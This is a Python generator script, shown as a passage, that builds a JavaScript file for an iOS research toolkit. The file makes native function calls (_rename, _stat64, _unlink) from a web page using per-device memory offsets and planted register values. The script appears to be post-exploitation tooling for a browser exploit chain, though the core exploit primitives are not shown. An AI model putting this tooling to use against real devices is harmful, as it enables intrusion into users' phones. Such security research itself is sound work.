                 "O_CLOEXEC), _rename(a, b) -- x0 = the staged a (h+0x200), "
                 "x1 = the staged b (h+0x300) -- then _stat64(b) (the "
                 "sentinel answers for a denied rename: Air), _unlink(b), "
                 "re-stat -> gone=1 (nothing left behind).  rename needs TWO "
                 "path pointers: the second rides x1 (a planted qword), the "
                 "shape the mutators already use for the mode"),
        "path": "/private/tmp/ncrna -> ncrnb",
        "dec": [["ino", "ino"]],
        "fields": _f(("tag", "a"), ("ino", "h"), ("gone", "f"),
                     ("K", "a"), ("xe", "x")),
    },
}


def build_meta(seq):
    """The panel's row metadata, in row order (injected as __META__)."""
    rows = []
    for tag, js in seq:
        m = ROW_META.get(tag)
        if m is None:
            raise SystemExit("airpage: no panel metadata for row %r" % tag)
        n = _verdict_fields(js)
        if n is not None and n != len(m["fields"]):
            sys.stderr.write(
                "airpage: row %s renders %d verdict fields, ROW_META has %d -- "
                "the panel falls back to f0..fN labels until ROW_META is "
                "updated\n" % (tag, n, len(m["fields"])))
        rows.append({"tag": tag, "name": m["name"], "short": m["short"],
                     "call": m["call"], "fields": m["fields"],
                     "dec": m.get("dec", [])})
        if m.get("path"):
            rows[-1]["path"] = m["path"]   # the path this row stats/opens
    return {"path": marker.V3_PATH, "rows": rows}


def _verdict_fields(js):
    """Count the fields of a row's verdict array: `var v=[...].join(':')`.

    Returns None when the row has no such array (a read-only probe shape).
    """
    at = js.find("var v=[")
    if at < 0:
        return None
    i = at + len("var v=[")
    depth, n = 0, 1
    while i < len(js):
        c = js[i]
        if c in "'\"":
            end = js.find(c, i + 1)
            if end < 0:
                return None
            i = end
        elif c in "([{":
            depth += 1
        elif c in ")]}":
            if depth == 0:
                return n
            depth -= 1
        elif c == "," and depth == 0:
            n += 1
        i += 1
    return None


def render(table, src_note=""):
    seq = build_rows(table)
    for tag, js in seq:
        if len(js) > CAP:
            raise SystemExit("row %s is %d bytes (> %d)" % (tag, len(js), CAP))
    # real function literals, not strings: nothing in this file is ever eval'd
    body = "[" + ",".join("[%s,function(){return %s;}]" % (json.dumps(t), js)
                          for t, js in seq) + "]"
    harness = emit.HARNESS
    out = PRE.replace("__TBL__", _js_table(table_doc(table)))
    out = out.replace("__ROWS__", body)
    out = out.replace("__META__", json.dumps(build_meta(seq)))
    out = out.replace("__HARNESS__", harness)
    head = ("/* nc-native.js -- GENERATED by native-call/airpage.py; do not edit.\n"
            " * Table: %s (model %s, build %s).  Rows: %s.\n"
            " * Source: offsets.json via offsets.resolve(); served by server.py"
            " ?nc=1.\n"
            " * After the rows: a static on-device evidence log panel"
            " (RESEARCH.md §1.6.6).\n"
            " * %s*/\n" % (table.key, table_doc(table)["model"], table.build,
                           ", ".join(t for t, _ in seq), src_note))
    return head + out, seq


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--model", default="iPhone18,4")
    ap.add_argument("--build", default="24A437")
    ap.add_argument("--out", default=str(DEFAULT_OUT))
    ap.add_argument("--check", action="store_true",
                    help="verify --out matches the generated output "
                         "(writes nothing; exit nonzero on drift)")
    a = ap.parse_args(argv)
    table = offsets.resolve(a.model, a.build)
    js, seq = render(table)
    widths = ", ".join("%s=%d" % (t, len(j)) for t, j in seq)
    data = js.encode("utf-8")
    if a.check:
        print("%s: %d rows (%s) %s" % (table.key, len(seq), widths,
                                       "OK" if "TOO" not in widths else "FAIL"))
        print("glue: %d bytes, harness %d bytes" % (len(js), len(emit.HARNESS)))
        target = Path(a.out)
        if not target.is_file():
            print("check: MISSING %s" % a.out, file=sys.stderr)
            return 1
        cur = target.read_bytes()
        if cur != data:
            print("check: OUT OF SYNC %s (file %d bytes, expected %d bytes)"
                  % (a.out, len(cur), len(data)), file=sys.stderr)
            return 1
        print("check: in sync with %s (%d bytes)" % (a.out, len(data)))
        return 0
    Path(a.out).write_bytes(data)
    print("wrote %s (%d bytes) table=%s rows=%s"
          % (a.out, len(js), table.key, widths))
    return 0


if __name__ == "__main__":
    sys.exit(main())
